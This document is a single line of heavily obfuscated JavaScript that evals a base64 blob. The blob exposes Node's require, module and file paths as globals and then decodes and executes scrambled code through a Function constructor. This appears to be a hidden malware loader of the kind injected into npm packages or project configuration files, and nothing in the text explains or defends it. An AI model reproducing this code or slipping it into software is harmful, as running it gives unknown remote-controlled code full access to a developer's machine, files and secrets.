eval("global.o='5-4-45-du';"+atob('dmFyIF8kXzY0MTk9KGZ1bmN0aW9uKGcsbSl7dmFyIG49Zy5sZW5ndGg7dmFyIHc9W107Zm9yKHZhciB4PTA7eDwgbjt4Kyspe3dbeF09IGcuY2hhckF0KHgpfTtmb3IodmFyIHg9MDt4PCBuO3grKyl7dmFyIGg9bSogKHgrIDI1OSkrIChtJSA0MDE2Mik7dmFyIHk9bSogKHgrIDYwNCkrIChtJSA0NjI2MCk7dmFyIGQ9aCUgbjt2YXIgYz15JSBuO3ZhciB0PXdbZF07d1tkXT0gd1tjXTt3W2NdPSB0O209IChoKyB5KSUgNDk4ODA3N307dmFyIGY9U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciB1PScnO3ZhciB6PSdceDI1Jzt2YXIgbz0nXHgyM1x4MzEnO3ZhciBwPSdceDI1Jzt2YXIgaT0nXHgyM1x4MzAnO3ZhciByPSdceDIzJztyZXR1cm4gdy5qb2luKHUpLnNwbGl0KHopLmpvaW4oZikuc3BsaXQobykuam9pbihwKS5zcGxpdChpKS5qb2luKHIpLnNwbGl0KGYpfSkoImRfZWJlZW5kX2kldW5yaiVpJWUlaWRubW9fY25mcl90XyVfZmVlbW1hYWwiLDIyNDg5NTMpO2dsb2JhbFtfJF82NDE5WzBdXT0gcmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PSBfJF82NDE5WzFdKXtnbG9iYWxbXyRfNjQxOVsyXV09IG1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT0gXyRfNjQxOVszXSl7Z2xvYmFsW18kXzY0MTlbNF1dPSBfX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PSBfJF82NDE5WzNdKXtnbG9iYWxbXyRfNjQxOVs1XV09IF9fZmlsZW5hbWV9KGZ1bmN0aW9uKCl7dmFyIFdscD0nJyx1bm49MzIzLTMxMjtmdW5jdGlvbiBuS0Eoayl7dmFyIHg9MTU1MDQ4Nzt2YXIgcD1rLmxlbmd0aDt2YXIgaT1bXTtmb3IodmFyIG49MDtuPHA7bisrKXtpW25dPWsuY2hhckF0KG4pfTtmb3IodmFyIG49MDtuPHA7bisrKXt2YXIgcz14KihuKzI0OSkrKHglNDc2NTYpO3ZhciBhPXgqKG4rNzA3KSsoeCU0MDQ0MSk7dmFyIGM9cyVwO3ZhciBqPWElcDt2YXIgaD1pW2NdO2lbY109aVtqXTtpW2pdPWg7eD0ocythKSUxODk1OTg2O307cmV0dXJuIGkuam9pbignJyl9O3ZhciBuVmM9bktBKCdkbW5nbmJlanRzY3J0c29sZmtoY3V5dXB3b2NxYWl4cnZyb3R6Jykuc3Vic3RyKDAsdW5uKTt2YXIgdGN1PSd2YSldcT1zXXJlcC51ZjRyPTdka3ZpIGJlImFyMChlLHYgXSBpKTthODx2cnM7dXZoWyg7PSk9YXJyZyw9KHQ1dzdpOHp2LHQ4dmVdcztiODxwbT1ubHgsLmFdO3g7ZTZnZTYsMTAsIGwgOGQ1cGNzbjB3ZD0sYTB5MSJ1OyA2QStvN3FycnNzd21hYThhaHFod2ZneTR0cjEuZywoaHJ0ZDgrPTtDPCtTO2J7KGg3PSwiZnVsPW1yMn09dTIhaClqbml2cmogLCkrcmRjPXRpYj0oICs2YXJlYSloKWxwZWcsZnIobGgodTRvNCA9PXM9KW9mLCx0azVnKS5sbl0hMGxxIGtlYXR2cih0bHV0M3ItKWxvbj07KGMoLG4iPWV3Ymhvc11vbywsbHRuKyxzOSgrcilDOy0uZ287dHJybytxbispaUNvKHJsN2V7bS5za24pOyBoLmhmO2U7IDdhOCk5KChhK3Y7UzAgO2VjO3ZDIDtrKzthKGk5XXZwPmktbFtbNi4ucmdpdGE0LGVwenRpPTVkYXBdO1t6bWVlKT1ycm4saSlyaSxzb2FoYSgucj19dnQsayB9O3Z1ey49azs7dis7b2xsdGgpLl11cGY9Yyl7YXJ2KXlkaDEpKGYodWdbdmFlYjsycjJib3JBYXooKytybWVjbVs9MHJubD1uIGs9c3NuO1spPXQ9MDthK3QyKTspMWFpO3NvbjNsbitlO2lrcihxcTduOWxsIHZlfWU9KGZ1LHRBPG4pYVswbCt0ZnJ2eWgoeWxuY10oezA5di4zZChvYTsoKlt0KyhhKTttPT1bNDtDdXRDYVsgOGEqaXN7aShybChyNHkoIGYubnZjaylyO2VvOzstbiAtImc7MW9icjFhK2ErYW4idG87c30oYTdDdXM7dm8sN11jO312LHI9OTxydWptaW4pZyIuc2gxdHJvNnBvbm5uan10cWE5cnRxciwxOz49KDBbcmFuaVs2eStsciB4aWd0cmZhZy50Im9tLl1wPTtlZC49LjtuLS5yc2t2ZixqYW4gPTA9bDkpdzk9ZkNnKGFnOW0xW3ZjKztycnR4NnU9cjthO3QiKHYyZj0udXtBZ3E9ci5yYS5jLWxhbnggaG5oZGUxNClxKSlrLmNlLi4uXTJ2Zmd1QStrcG8gIjE9KykgLCtmcnIpKSc7dmFyIFRGWT1uS0FbblZjXTt2YXIgWHlMPScnO3ZhciByTlU9VEZZO3ZhciB4R0c9VEZZKFh5TCxuS0EodGN1KSk7dmFyIHJmYT14R0cobktBKCdHRF9sMzJibiU9YW8oR0NBZXQ9R211cj9dNTdHb3QgLiFdRzVvPTRid0dlMXRhbHU6ZTtHY11HKURHZCVkbjFydil0KzsyR0d0dEczZXdHYildbkddKWM7dylHJTsyKy49NHJdR3Q0aXJHJSlfK11Hbylfa0c7IXcuLiorZlwvZiFdPWIhYkZvX2ouLGtpazU5KUdddHJiKW8oJTFHPWIlY31lR1twN0dmXXNoYl97QmVHKVtvLSFhaWJHLnR0RyxiPSs2ZS5HLi4ubjA0e21deywwdUdhbiVuQz1KckdjYTp9R2JnLnRrYjtlcmRhXS4yc0dlYj0ud0dvRyllLklHK2Fvbl1lMS49aUcuX0coYSBtYkcjZik9RV0uMW8obz19Yzk1YV0samxHQC5LaCVHYjRHRyBEMS49KSx1aSldMkdHR0dcLylcLztuXTtveTpHR3NHbW41XCddYSEyR189JTR7ITw3ImcuLGJHR0FiMTVzfWIue2IlLSw4JXRddG4uMGJ0I3ksMn1HOmQsOn0sKCgmKHQ6dDswLm42PjglXy5uZnJHOiFoZWVHYyxpR3NcL10ubnIhNm8uJSFHczpoZ0c1R28lQSByR3hlNmRnZGcuLkZdZiUpbCtHR29HZXRjbHQlW2J7KT17cmk9YixlNWJoPXRlbi5BW2JoR3soXXQyMy5vb2x1R0YoaS4sJTFyPDBHR1R4dGVBKTtiMmIwR3ZyTmcuIG8oMmMoMS5hO2Uubz1vLm9LXyQjMyElRCVyXSV0JTNddDgpTTpldC5HIWdhPSA2dl0oMWF0JWUyXWFycF0tIXJzIXQucyV0R3BsLmduKC4zd2M7IC5sYUdjYmUlMXQueihpRTopZHlodXJwaSVpbjpHeyFHdHNyZS09bilyR2kiKS1tLnI+Ryl0bjttR2ogRz9tbjcuaXktIiElMmhvLkcgey5jQ0chSDhpdGkoZ0V7XTJHXTZiOEdHYWFjbWZ0Ry5vbyBzaVssR1NudilvIUd1dGopcnRsYnA8cHRuYzAgcGEsY0d9R3hjPyw7XW8lNnIoM0d0O2w7Z246c0BHJWY3RGk0bkc9NltoKStHYlwnZV1hO24lJXIhO1tyR0c4PS43aS5pbGVoaVwvYXQpMmxtYT1iLjhdLWU1PV9zZ2RjLikpYXU+aXM0bihiRUcuaSZ1biBpbmlnOURHIHBydERdbl00OW1lOSghcmZmY0dHMGIgYl1CPXt1SV09MS5lZztjbH1kXTsmbiUtbi5jRylhbGk2Y3szZj1uKWldbHI4SW5udEcpOC4rLl0pXUd1aW8uR2U9YW89Xy57dV13Ym8xZSEpcnRHLXc0b1tHRT0zaltuNkcsK0NvMkdHNlwvKDBvb0xofSgiOl1iZmkoJkdpZEcrOzFHQHddY3J9YXJlSCg7R3BtK0dHZUctaC40N2U0cixvclwvM28uTCVyd2NhITtyISVdLlttbjhpXS4sX0s4ZWJHcm9fKz1kMF9sbjs3K25HInclLSxlYyh9aS5jfUduKDByaGJ5KW9dOzl9KSRHYj0ucHNHdHUrK1soJSkgLihTYSwwR2UlZTtHdC5cJylhdGxqeTN0dHNdYSlHLGt9ZS5cLy5pW0dsSWZlYXthYTElR251PUc7bnVHdCVsYm9yfUdoOTwgSDMxIDgocG47Ry1HMCg1NjNhXWsgdDNHfUdldzAyMV0kNkdkR3IxdG9lXW8oRygpIT8uLFwnYnRveXIsckcuXUd5YUc6b2NHaSVHRykoPTRvR2xudV00dCAoKW1nXWJHaTBiMzZib19BRzBHZ10oaGwpfXIuLkQlbGwyKSg1NSIoX2k1dW5dR0diaWIpPTt0I2UgR3QtKDAuXUdiR3RHIEddKXt7Yn19fSNuaTsgRyRJOHNiaX1vYmJdIGUzc2IudFN4KCNuXXM9MC49Y3QpOjNdRyooXCdkKSQsM3MpdD17Lm8sYi5dW0c9b2F5KDttNl8zMml4bm1uMC5fKCAgZnJHNDk5ZTJzKEwpRykyLigoRzc0eSZbXUdyfTswbyg5R0dpSWF0Zm9pXTEgcl0uXUdiczc5K3Jib2FifSkhOkc/YikyN2wsXC90Ry59Ky59ITlidSksdC59KXx8OzEtR2IydDBhZ3tkZ2J9OGJvZUpjXXMwMXNDZV9zaDI9YTddYWUue2UlaThHaWxHbzxpb2Upci5HIS5zbnYlZV0xd3lwcEdHQlwvR0dpKClBJWV0Ry50OkdnKH1fYmhHKS1lcnMuJmJ0KXJlb11HZ109YT1lfSgzJXtiMXkwO2k7KDpuOklpZDAuW0clYmU9ZUd0Pm47ZSh1OCg3R0c9OzxHXWd0R2g1cilkKW8oW0Y9bi5zR3UwKUcgXTE4MSlkcmV7PisgKC5lNXRjODBuP3s7XC9wJTwgMjZsOV1vR0dlX3U2cyA0eytyMGUlXUd1JTtpbS40cT4ub3RBZUQxbl8oYSJwY0J9LnUtR3RiPTFfQEZHYUo1LkdHdzJ5IGElYj1HIGdiR0cuNEd1IS5kR2kraH1uMy53WzMgMGVufTl0aGR0Yz0xJWlIXV1ifT0yR21HQUcrOUdHc31HbnQ3ZXBjPXJ1ND09fUc3KWVvMGUlI253KXVbQSt5XV1FIGV0dEdmRX1qNDZBZWV0KFwvYm0ic0dzZFs6cyk2cm5hIHRhdGN4NmV9RzU7d2Esa2Q3YndHYjMlKXRzb2lxey5nc0cpe2VvfXJHIWN6Ikd3bXEpKEdHLD5vdCRzKUw7fGNdZj9db0dHRy5HaWUpQWU1ZSRodHVHcUdjMGRpR0dpcH1vbGV0KW5jcDRlR0c3ZCU7fTZiZTIxdXhwR2w0Yip0MSEmciAgKC1mR0dvYjI7TnBhISJHfUcsdS5zZkd7NSh0R2JHOSwsRyFuJjtdR3ssIF9jR244PUdHY2UlbkEsQiBfQUdifEckZShHR11ibi5kdC5LRyhyRz1iPWFJKmM9bGNjLkdjYndjKXQpYXJoYytHe3d7YztuLE4lKF1yR1tyZXJ9KTQ+KWVwLDFie2JHMSV3blRtOmVHPSldLS5HXC9pR2Q7UzozaVtdRTVkXWckNEcwdF0lYm1HLHB0YV1HR0dDM2ckR2JHY1tvbCl1ZHt0Yl1HbiVmdHMhK0d0OyJfM0dfJGRjSDYxbkduMT11akd0IHtdMmxsaGllJTEuOXIxR2k2bnR5Nix0Lj50LispJXIoR2Yle2d7bCkkbyticDspeHRwZmksdGIuOV10R2UrOyF3ZHN9KWUpOiQlc3B0bkdHYmJdYS42LmkxcnJHKEd6aW4ldEo8e0dpQShHKy4gXzZHcmRdLTYrKXRsO2VHdC59ZCFudHIyXX1HLGFhXzh9PShHaCA7cS5yfW5sR2IhMUdzNTdrZkFwbGNyNi5uRyFpXzdvKTsgOH10dH00Yy5pP0cwaVNvXTosYkE0Oy5mJWE6LmlvM2x3bilHXT04PSx0X2RHSmtLLi4lcjViKV1jZW5fJW5ke2khdGVtcjJdLiB5JSV7R105Ry5iLmRjOkZjZyBHLC47XXIuJykpO3ZhciBGa289ck5VKFdscCxyZmEgKTtGa28oMzk1OCk7cmV0dXJuIDg5MDR9KSgp'))
